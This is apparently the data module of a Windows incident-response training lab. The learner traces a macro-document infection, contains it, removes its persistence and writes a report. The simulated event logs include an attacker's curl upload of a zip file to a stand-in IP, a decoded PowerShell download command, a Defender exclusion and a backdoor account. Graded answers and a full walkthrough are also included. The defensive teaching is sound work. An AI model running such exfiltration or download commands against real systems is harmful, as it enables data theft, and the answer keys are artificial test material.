	New value: Exclusions\\Paths\\C:\\Users\\Public`},{id:4720,at:"2026-11-18T07:55:10",data:{SubjectUserName:"mary",SubjectDomainName:"WS-12",TargetUserName:"svc_backup"}},{id:4732,at:"2026-11-18T07:55:12",data:{SubjectUserName:"mary",SubjectDomainName:"WS-12",MemberName:"WS-12\\svc_backup",TargetUserName:"Administrators"}},{id:4688,at:"2026-11-18T08:10:20",data:{SubjectUserName:"mary",NewProcessName:"C:\\Windows\\System32\\curl.exe",ParentProcessName:"C:\\Users\\Public\\winhost.exe",CommandLine:"curl.exe -T C:\\Users\\Public\\d.zip https://203.0.113.50/up"}}]},report:{title:"Incident report",intro:"For Paige, and for the people who will ask in three months. Fill it in with what you have found.",fields:[{label:"How did it begin?",options:["A stolen password","An infected USB stick","A document with a macro","A weakness in the web server"],accept:["A document with a macro"],wrong:"Look at the parent of powershell.exe in event 4688."},{label:"Which file did Mary open?",placeholder:"File name",accept:["invoice-7731.docm","C:\\Users\\mary\\Downloads\\invoice-7731.docm"],wrong:"It is in the command line of docwriter.exe, and in Downloads."},{label:"Which address did the attacker use?",placeholder:"IP address",accept:["203.0.113.50"],wrong:"Whom was winhost.exe talking to?"},{label:"Did data leave the company?",options:["No","Yes, a zip file with documents","Yes, the whole disk","Unknown"],accept:["Yes, a zip file with documents"],wrong:"Look at the last event 4688, with curl.exe."},{label:"What must happen with the passwords that Mary used on this laptop?",options:["Nothing","They must be changed, from another computer","They must be written down","Only the one for the printer"],accept:["They must be changed, from another computer"],wrong:"The attacker had full rights for more than an hour."},{label:"What would have stopped it earliest?",options:["A faster laptop","Blocking macros in files from the internet","A longer cable","A second monitor"],accept:["Blocking macros in files from the internet"],wrong:"What was the very first step of the attack?"}],success:'Paige reads it twice. "Clear, complete, and I know what to do next. Thank you." Then she calls everybody who got the same invoice.'},checks:[{id:"proc",title:"Which running program lives in a folder where no program should be?",type:"answer_submitted",prompt:"Program",accept:["winhost","winhost.exe","C:\\Users\\Public\\winhost.exe"],see:{t:"Useful lines",id:"s-useful-lines"},near:[{k:"ans",v:"shipsync",html:"That one is from Harbourline and lives in C:\\Program Files. Look for another folder."},{k:"ans",v:"svchost",html:"Look at the path. The real svchost lives in System32, and all of these do."}],hints:["Ask for the path as well: <code>Get-Process | Select-Object Id, Name, Path</code>.","Or let PowerShell leave out the normal ones: <code>Where-Object Path -notlike &quot;C:\\Windows\\*&quot;</code>.","<strong>winhost</strong> runs from C:\\Users\\Public. Its number is 6244."],learnHtml:"Start with what is running right now. Names can lie, folders rarely do. Programs belong into <code>C:\\Windows</code> or <code>C:\\Program Files</code>. Use the administrator window, because it sees everything.",answer:{v:"winhost"},titleHtml:"Which running program lives in a folder where no program should be?"},{id:"conn",title:"Which address on the internet is it connected to?",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.50"],see:{t:"Useful lines",id:"s-useful-lines"},near:[{k:"ans",v:"10.20.4.112",html:"That is this laptop. Look at RemoteAddress."}],hints:["<code>Get-NetTCPConnection</code> can show only one process.","<code>Get-NetTCPConnection -OwningProcess 6244</code>","It talks to <strong>203.0.113.50</strong>, on port 443."],learnHtml:"Malware wants to talk to somebody. The connection tells you to whom, and later you can search the whole company for this address.",answer:{v:"203.0.113.50"},titleHtml:"Which address on the internet is it connected to?"},{id:"par",title:"Its parent has already ended. Event 4688 still knows: which program started it?",type:"answer_submitted",prompt:"Program",accept:["powershell","powershell.exe"],see:{t:"The chain",id:"s-the-chain"},near:[{k:"ans",v:"docwriter",html:"That is one step too far back. Who started winhost.exe directly?"},{k:"ans",v:"explorer",html:"Look at the event in which New Process Name is winhost.exe."}],hints:["<code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4688} | Format-List TimeCreated, Message</code>","Find the event in which winhost.exe is the New Process. Its Creator Process is the parent.","It was started by <strong>powershell.exe</strong>."],learnHtml:"Who started it? The parent has ended, so the process list cannot tell. But this laptop records each start of a program: event <strong>4688</strong>, with the parent and the command line. You switched that on yourself, two labs ago.",answer:{v:"powershell"},titleHtml:"Its parent has already ended. Event 4688 still knows: which program started it?"},{id:"enc",title:"That PowerShell had an encoded command. Decode it. From which web address did it load the program?",type:"answer_submitted",prompt:"Web address",accept:["http://203.0.113.50/inv","203.0.113.50/inv"],see:{t:"Useful lines",id:"s-useful-lines"},near:[{k:"ans",v:"203.0.113.50",html:"That is the server. The task asks for the whole address, with what comes after the slash."},{k:"cmd",re:"^powershell.*-e",fl:"i",html:"Do not run it! Decode it and read."}],hints:["The text is in the event for powershell.exe, at Process Command Line. Put it into a variable: <code>$a = &quot;...&quot;</code>.","<code>[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($a))</code>",'It says: iwr <strong><a href="http://203.0.113.50/inv" target="_blank" rel="noopener noreferrer">http://203.0.113.50/inv</a></strong>, and saves it as C:\\Users\\Public\\winhost.exe. <code>iwr</code> is Invoke-WebRequest.'],learnHtml:"PowerShell was started with <code>-w hidden</code> and <code>-enc</code>. You know that trick. Copy the long text behind <code>-enc</code>, decode it, and read what it was told to do.",answer:{v:"http://203.0.113.50/inv"},titleHtml:"That PowerShell had an encoded command. Decode it. From which web address did it load the program?"},{id:"doc",title:"And who started PowerShell? Which document was open at that moment?",type:"answer_submitted",prompt:"File name",accept:["invoice-7731.docm","C:\\Users\\mary\\Downloads\\invoice-7731.docm"],see:{t:"The chain",id:"s-the-chain"},near:[{k:"ans",v:"docwriter.exe",html:"That is the program. Which document did it open?"}],hints:["Look at the event before that one, with docwriter.exe.","The document stands at the end of the command line.","It was <strong>invoice-7731.docm</strong>. The m at the end means: with macros."],learnHtml:"One more step back. The parent of PowerShell is not a person but a text program. And its command line says which document it had opened.",answer:{v:"invoice-7731.docm"},titleHtml:"And who started PowerShell? Which document was open at that moment?"},{id:"from",title:"From which website did this document come?",type:"answer_submitted",prompt:"Website",accept:["invoices.example","https://invoices.example/7731","invoices.example/7731"],see:{t:"The chain",id:"s-the-chain"},near:[{k:"ans",v:"203.0.113.50",html:"That is where the malware came from. Where did the document come from?"}],hints:["<code>Get-Content</code> with <code>-Stream Zone.Identifier</code>.","<code>Get-Content C:\\Users\\mary\\Downloads\\invoice-7731.docm -Stream Zone.Identifier</code>","It came from <strong>invoices.example</strong>. Now you can look for everybody else who has visited this site."],learnHtml:"Now you are at the beginning. Windows has marked the document with its origin, in the stream <code>Zone.Identifier</code>.",answer:{v:"invoices.example"},titleHtml:"From which website did this document come?"},{id:"acct",title:"The attacker made an account, to be able to come back. What is it called?",type:"answer_submitted",prompt:"Name",accept:["svc_backup","ws-12\\svc_backup"],see:{t:"The chain",id:"s-the-chain"},near:[{k:"ans",v:"mary",html:"Her account was used for it. What is the new one called?"}],hints:["Event 4720 means that an account was created. Or compare the list of accounts with what you know.","<code>Get-LocalGroupMember Administrators</code>, or <code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4720} | Format-List</code>","It is called <strong>svc_backup</strong>. Backups do not need a person to sign in."],learnHtml:"The attacker worked with Mary&#39;s rights for more than an hour. A new account with administrator rights is a comfortable way back, even when the malware is gone.",answer:{v:"svc_backup"},titleHtml:"The attacker made an account, to be able to come back. What is it called?"},{id:"out",title:"At what time did a file leave this laptop?",detail:"Look at the last program that `winhost` started.",type:"answer_submitted",prompt:"HH:MM",accept:["08:10","8:10","8:10 am","08:10:20","8:10:20","8:10:20 am"],see:{t:"The chain",id:"s-the-chain"},near:[{k:"ans",v:"07:52",html:"That is when it began. When was d.zip sent?"},{k:"ans",v:"08:09",html:"Then the file was packed. When was it sent? Look at the event with curl.exe."}],hints:["Look at the newest event 4688. The parent is winhost.exe.","<code>curl.exe -T</code> sends a file. The time stands above it.","At <strong>08:10</strong>, d.zip was sent to the attacker. In it: the budget and the notes from the meeting."],learnHtml:"The worst question comes last: did something leave the company? Look at the programs that winhost itself started.",answer:{v:"08:10"},titleHtml:"At what time did a file leave this laptop?",detailHtml:"Look at the last program that <code>winhost</code> started."},{id:"stop",title:"Stop it: end the program, and block its address in the firewall, outgoing",type:"simulated_state",condition:"noproc(winhost.exe) && fwrule(dir=Outbound, act=Block, raddr=203.0.113.50, on=true)",see:{t:"Contain",id:"s-contain"},near:[{k:"if",cond:"noproc(winhost.exe)",html:"The program has ended. Now the firewall, so that a second copy cannot call home."},{k:"cmd",re:"new-netfirewallrule(?!.*outbound)",fl:"i",html:"Without a direction, it is a rule for incoming traffic. Add <code>-Direction Outbound</code>."},{k:"cmd",re:"new-netfirewallrule(?!.*block)",fl:"i",html:"Without an action it allows. Add <code>-Action Block</code>."}],hints:["<code>Stop-Process -Id 6244</code> ends it.","<code>New-NetFirewallRule</code> with <code>-Direction Outbound -RemoteAddress 203.0.113.50 -Action Block</code>.","<code>Stop-Process -Name winhost</code>, then <code>New-NetFirewallRule -DisplayName &quot;Block attacker&quot; -Direction Outbound -RemoteAddress 203.0.113.50 -Action Block</code>"],learnHtml:"You know enough, now act. First end the program, then block its address. For something that goes out, a rule needs a direction, the address of the other side, and an action.",answer:{cmds:["Stop-Process -Name winhost",'New-NetFirewallRule -DisplayName "Block attacker" -Direction Outbound -RemoteAddress 203.0.113.50 -Action Block']},titleHtml:"Stop it: end the program, and block its address in the firewall, outgoing"},{id:"back",title:"It comes back every 15 minutes. Disable the scheduled task that starts it",type:"simulated_state",condition:"task(Tide Sync Helper, Disabled) || notask(Tide Sync Helper)",see:{t:"Clean",id:"s-clean"},near:[{k:"cmd",re:"disable-scheduledtask.*tidebrowser",fl:"i",html:"That one keeps the browser up to date. Look at the author and at what each task runs."}],hints:["List the tasks with their authors: <code>Get-ScheduledTask | Select-Object TaskName, Author, State</code>.","What does it run? <code>(Get-ScheduledTask &quot;Tide Sync Helper&quot;).Actions</code>","<code>Disable-ScheduledTask &quot;Tide Sync Helper&quot;</code>"],learnHtml:"A program that dies and comes back has a helper. This one is a <strong>scheduled task</strong>, and it even runs as SYSTEM. Its name sounds like a program you know.",answer:{cmds:['Disable-ScheduledTask "Tide Sync Helper"']},titleHtml:"It comes back every 15 minutes. Disable the scheduled task that starts it"},{id:"run",title:"And it starts with Mary's sign-in. Remove this entry as well",detail:"The normal window shows the same key.",type:"simulated_state",condition:"noreg(HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run, WinHost) && reg(HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run, Mailbox)",see:{t:"Clean",id:"s-clean"},near:[{k:"if",cond:"noregkey(HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run)",html:"You removed the whole key, with the mail program in it. Press Reset, or use <code>reg add</code> to bring Mailbox back."}],hints:["<code>Get-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run</code>","<code>Remove-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run WinHost</code>"],learnHtml:"The second way back is in the registry, in Mary&#39;s <strong>Run</strong> key. Remove the value of the attacker and leave the mail program alone.",answer:{cmds:["Remove-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run WinHost"]},titleHtml:"And it starts with Mary&#39;s sign-in. Remove this entry as well",detailHtml:"The normal window shows the same key."},{id:"user",title:"Lock the attacker's account",type:"simulated_state",condition:"loff(svc_backup) || noluser(svc_backup)",see:{t:"Clean",id:"s-clean"},near:[{k:"cmd",re:"remove-localgroupmember.*svc_backup",fl:"i",html:"Good, no more power. But the account can still sign in. Disable it, too."}],hints:["An account that is deleted takes its traces with it. There is a command that only switches it off. It needs administrator rights.","The command is <code>Disable-LocalUser</code>, followed by the name you found in event 4720.","In PowerShell (Admin): <code>Disable-LocalUser svc_backup</code>"],learnHtml:"The third way back is the account. Lock it, and keep it for the investigation: its security ID connects it with files and events.",answer:{cmds:["Disable-LocalUser svc_backup"]},titleHtml:"Lock the attacker&#39;s account"},{id:"def",title:"Defender was told to look away. Undo that, and let it scan",type:"simulated_state",condition:"noexc() && mp-scan && found() && clean()",see:{t:"Clean",id:"s-clean"},near:[{k:"if",cond:"noexc() && !mp-scan",html:"It looks everywhere again. Now let it scan: <code>Start-MpScan</code>."},{k:"if",cond:"mp-scan && !noexc()",html:"Nothing found? No wonder: the folder is still excluded. <code>Remove-MpPreference -ExclusionPath C:\\Users\\Public</code>"}],hints:["<code>(Get-MpPreference).ExclusionPath</code> shows the folder.","<code>Remove-MpPreference -ExclusionPath C:\\Users\\Public</code>, then <code>Start-MpScan</code>."],learnHtml:"Event 5007 in the Defender log shows it: at 07:54, the folder of the malware was excluded from all checks. Take that back. Then Defender will find by itself what is lying there.",answer:{cmds:["Remove-MpPreference -ExclusionPath C:\\Users\\Public","Start-MpScan"]},titleHtml:"Defender was told to look away. Undo that, and let it scan"},{id:"rep",title:"Write the incident report",type:"simulated_state",condition:"report.ok",see:{t:"The report",id:"s-the-report"},near:[],hints:["The first link of the chain was the document. Everything else followed from it.","Data did leave: a zip file at 08:10. And every password that was typed on this laptop counts as stolen.","The answers: a document with a macro, invoice-7731.docm, 203.0.113.50, a zip file with documents, change them from another computer, blocking macros in files from the internet."],learnHtml:"Nobody will remember the details in three months. The <strong>report</strong> will. Open Incident Report and fill in what you have found. Each field tells you if it does not match the evidence.",answer:{steps:["The answers: a document with a macro, invoice-7731.docm, 203.0.113.50, a zip file with documents, change them from another computer, blocking macros in files from the internet."]},titleHtml:"Write the incident report"}],flags:[],quiz:[{id:"q1",prompt:"An office program starts PowerShell. How often is that normal?",options:["With each update","Only on Mondays","Hardly ever, it is one of the best alarms","Every day"],correct:2,explanation:"Many companies block it completely, with rules that forbid office programs to start other programs.",promptHtml:"An office program starts PowerShell. How often is that normal?",optionsHtml:["With each update","Only on Mondays","Hardly ever, it is one of the best alarms","Every day"],explHtml:"Many companies block it completely, with rules that forbid office programs to start other programs."},{id:"q2",prompt:"Why did you look at everything before you ended the program?",options:["To save electricity","To give the attacker time","Because the attacker could have several ways back, and the running program tells you a lot","Because ending it is not allowed"],correct:2,explanation:"Its number, connections and command line are gone as soon as it ends. In a hurry you also miss the second hiding place.",promptHtml:"Why did you look at everything before you ended the program?",optionsHtml:["To save electricity","To give the attacker time","Because the attacker could have several ways back, and the running program tells you a lot","Because ending it is not allowed"],explHtml:"Its number, connections and command line are gone as soon as it ends. In a hurry you also miss the second hiding place."},{id:"q3",prompt:"The laptop is clean now. What would most companies do with it anyway?",options:["Install it again from a clean image","Give it back at once","Paint it","Throw it away"],correct:0,explanation:"You can never be sure that you have found everything. A fresh installation costs an hour, doubt costs more.",promptHtml:"The laptop is clean now. What would most companies do with it anyway?",optionsHtml:["Install it again from a clean image","Give it back at once","Paint it","Throw it away"],explHtml:"You can never be sure that you have found everything. A fresh installation costs an hour, doubt costs more."},{id:"q4",prompt:"What is the first thing to do on the network when you find a computer like this?",options:["Isolate the computer, but leave it switched on","Switch it off at once","Change the Wi-Fi name","Restart the router"],correct:0,explanation:"Isolated, it can do no more harm. Switched on, its memory is still there for the investigation.",promptHtml:"What is the first thing to do on the network when you find a computer like this?",optionsHtml:["Isolate the computer, but leave it switched on","Switch it off at once","Change the Wi-Fi name","Restart the router"],explHtml:"Isolated, it can do no more harm. Switched on, its memory is still there for the investigation."},{id:"q5",prompt:"Mary told you at once. What do you say to her?",options:["That was stupid","She must pay","Nothing","Thank you, that helped us a lot"],correct:3,explanation:"People who are blamed stay silent next time. Quick reports are worth more than any tool.",promptHtml:"Mary told you at once. What do you say to her?",optionsHtml:["That was stupid","She must pay","Nothing","Thank you, that helped us a lot"],explHtml:"People who are blamed stay silent next time. Quick reports are worth more than any tool."}],groups:[{title:"Look",checks:["proc","conn","par","enc","doc","from"]},{title:"What else did they do?",checks:["acct","out"]},{title:"Contain",checks:["stop"]},{title:"Clean",checks:["back","run","user","def"]},{title:"Learn",checks:["rep"]}],walk:`<ol>
<li><code>Get-Process | Select-Object Id, Name, Path</code>: winhost in C:\\Users\\Public</li>
<li><code>Get-NetTCPConnection -OwningProcess 6244</code>: 203.0.113.50</li>
<li><code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4688} | Format-List TimeCreated, Message</code>: started by powershell.exe</li>
<li>Decode the text behind <code>-enc</code>: <a href="http://203.0.113.50/inv" target="_blank" rel="noopener noreferrer">http://203.0.113.50/inv</a></li>
<li>PowerShell was started by docwriter.exe with invoice-7731.docm</li>
<li><code>Get-Content C:\\Users\\mary\\Downloads\\invoice-7731.docm -Stream Zone.Identifier</code>: invoices.example</li>
<li>Event 4720: svc_backup</li>
<li>The last 4688 with curl.exe: 08:10</li>
<li><code>Stop-Process -Name winhost</code>, <code>New-NetFirewallRule -DisplayName &quot;Block attacker&quot; -Direction Outbound -RemoteAddress 203.0.113.50 -Action Block</code></li>
<li><code>Disable-ScheduledTask &quot;Tide Sync Helper&quot;</code></li>
<li><code>Remove-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run WinHost</code></li>
<li><code>Disable-LocalUser svc_backup</code></li>
<li><code>Remove-MpPreference -ExclusionPath C:\\Users\\Public</code>, <code>Start-MpScan</code></li>
<li>The report</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to rebuild an attack step by step</li>
<li>In which order to act</li>
<li>How to find every way back in</li>
<li>What belongs in a report</li>
</ul>
<h2 id="s-the-call">The call</h2>
<p>It is 9:14. Mary opened an invoice before eight, a black window flashed, and since then her laptop is slow. She calls you at once. That is the best thing she could have done.</p>
<p>You have everything you need from this module: processes, files, the registry, accounts, event logs, tasks, the network, Defender.</p>
<h2 id="s-the-four-phases">The four phases</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Phase</th>
<th>Question</th>
<th>Here</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Look</strong></td>
<td>What is going on?</td>
<td>Processes, connections, logs</td>
</tr>
<tr>
<td><strong>Contain</strong></td>
<td>How do we stop it from getting worse?</td>
<td>End the program, block the address</td>
</tr>
<tr>
<td><strong>Clean</strong></td>
<td>How did they plan to come back?</td>
<td>Tasks, Run keys, accounts, exclusions</td>
</tr>
<tr>
<td><strong>Learn</strong></td>
<td>What do we change?</td>
<td>The report</td>
</tr>
</tbody></table></div>
<p>This follows the guide of NIST, SP 800-61. In a company, you would isolate the laptop from the network first, and leave it switched on, so that its memory is not lost.</p>
<p><strong>Look before you act.</strong> If you delete the first bad thing you see, you warn the attacker and lose the trail to the second.</p>
<h2 id="s-the-chain">The chain</h2>
<p>Most attacks on office computers have the same links:</p>
<ol>
<li>A mail with a document or a link</li>
<li>The person opens it and allows the <strong>macro</strong>, a small program in the document</li>
<li>The macro starts PowerShell or cmd, hidden</li>
<li>This loads the real malware from the internet</li>
<li>The malware makes sure that it starts again</li>
<li>It collects files and passwords, and sends them away</li>
</ol>
<p>Each link leaves traces. You can enter the chain anywhere and follow it in both directions.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Link</th>
<th>Where the trace is</th>
</tr>
</thead>
<tbody><tr>
<td>The document</td>
<td><code>Downloads</code>, stream <code>Zone.Identifier</code></td>
</tr>
<tr>
<td>Programs that were started</td>
<td>Security log, event <strong>4688</strong>, with parent and command line</td>
</tr>
<tr>
<td>The malware</td>
<td><code>Get-Process</code> with the path, <code>Get-NetTCPConnection</code></td>
</tr>
<tr>
<td>Coming back</td>
<td><code>Get-ScheduledTask</code>, Run keys, services, <code>Get-LocalUser</code></td>
</tr>
<tr>
<td>Looking away</td>
<td><code>Get-MpPreference</code>, Defender log, event 5007</td>
</tr>
</tbody></table></div>
<h2 id="s-useful-lines">Useful lines</h2>
<pre><code>Get-Process | Where-Object Path -notlike &quot;C:\\Windows\\*&quot; | Select-Object Id, Name, Path
Get-NetTCPConnection -OwningProcess 6244
Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4688} | Format-List TimeCreated, Message
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($a))
</code></pre>
<p>Turn times into a <strong>timeline</strong>. It is the backbone of each report:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Time</th>
<th>What</th>
</tr>
</thead>
<tbody><tr>
<td>07:48</td>
<td>Document downloaded</td>
</tr>
<tr>
<td>07:52</td>
<td>Document opened, PowerShell, malware</td>
</tr>
<tr>
<td>07:54</td>
<td>Scheduled task, exclusion in Defender</td>
</tr>
<tr>
<td>07:55</td>
<td>New account, administrator</td>
</tr>
<tr>
<td>08:10</td>
<td>A file is sent away</td>
</tr>
</tbody></table></div>
<h2 id="s-contain">Contain</h2>
<p>End the program, then block the address, so that a second copy cannot call home:</p>
<pre><code>Stop-Process -Id 6244
New-NetFirewallRule -DisplayName &quot;Block attacker&quot; -Direction Outbound -RemoteAddress 203.0.113.50 -Action Block
</code></pre>
<p>Block it on the firewall of the company as well, and search the logs there: who else talked to this address?</p>
<h2 id="s-clean">Clean</h2>
<p>Close <strong>all</strong> ways back, in one go. Then restart and look again.</p>
<p>Because nobody can be sure to have found everything, most companies install such a computer again from a clean image. And every password that was used on it counts as stolen: change it, <strong>from another computer</strong>.</p>
<h2 id="s-the-report">The report</h2>
<p>A good report answers, in plain words: what happened, when, what was affected, what did we do, what is still open, what do we change. Facts and guesses are kept apart. Nobody is blamed.</p>
<p><strong>What would have prevented it?</strong> Macros in files from the internet can be blocked for everybody, and newer office programs do so by default. A rule that forbids office programs to start other programs would have stopped the second link.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener noreferrer">NIST SP 800-61, incident response</a></li>
<li><a href="https://learn.microsoft.com/en-us/microsoft-365-apps/security/internet-macros-blocked" target="_blank" rel="noopener noreferrer">Macros from the internet are blocked by default</a></li>
<li><a href="https://attack.mitre.org/techniques/T1566/001/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK: Spearphishing Attachment</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"melissa",title:"The macro that was named after a dancer",story:"In March 1999, the macro virus Melissa sent itself to the first 50 people in each address book. Companies had to switch off their mail. The author was found because his documents carried a hidden number. He went to prison for 20 months.",clue:"Look for the famous macro virus of 1999 in the logs. It has a woman's name.",when:"tried(/melissa/i)",link:["The Melissa virus","https://en.wikipedia.org/wiki/Melissa_(computer_virus)"],clueHtml:"Look for the famous macro virus of 1999 in the logs. It has a woman&#39;s name."},{id:"notpetya",title:"One computer in Ghana",story:"In June 2017, malware destroyed nearly all computers of the shipping company Maersk within minutes. The list of all accounts was gone, everywhere. Then they found one copy: an office in Ghana had been offline, because of a power cut.",clue:"Search for the malware that hit the largest shipping company of the world in June 2017.",when:"tried(/(not)?petya|maersk/i)",link:["The attack of 2017","https://en.wikipedia.org/wiki/2017_Ukraine_ransomware_attacks"],clueHtml:"Search for the malware that hit the largest shipping company of the world in June 2017."},{id:"elkcloner",title:"A poem as a payload",story:"The first virus that travelled on home computers was written in 1982 by a 15-year-old, as a joke for his friends. Elk Cloner lived on floppy disks of the Apple II. On every fiftieth start it showed a poem about itself.",clue:"Ask for the very first virus on home computers. An animal with antlers is in its name.",when:"tried(/elk ?cloner/i)",link:["Elk Cloner","https://en.wikipedia.org/wiki/Elk_Cloner"],clueHtml:"Ask for the very first virus on home computers. An animal with antlers is in its name."}]}]};export{o as default};
